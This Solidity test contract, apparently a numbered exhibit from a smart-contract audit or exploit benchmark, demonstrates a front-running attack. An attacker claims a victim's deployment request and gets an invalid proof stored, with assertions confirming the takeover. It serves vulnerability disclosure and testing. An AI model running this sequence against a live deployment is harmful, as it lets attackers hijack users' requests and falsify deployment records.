// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_196_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("exploit-project-l05");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pid, reqId);
        assertTrue(accepted, "attacker claim failed");

        string memory garbage = "not-a-valid-proof-!!!";
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, reqId, garbage);

        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(worker, attacker, "attacker is not deployWorkerAddr");
        assertEq(blueprint.getDeploymentProof(reqId), garbage, "garbage proof was not stored");
    }
}
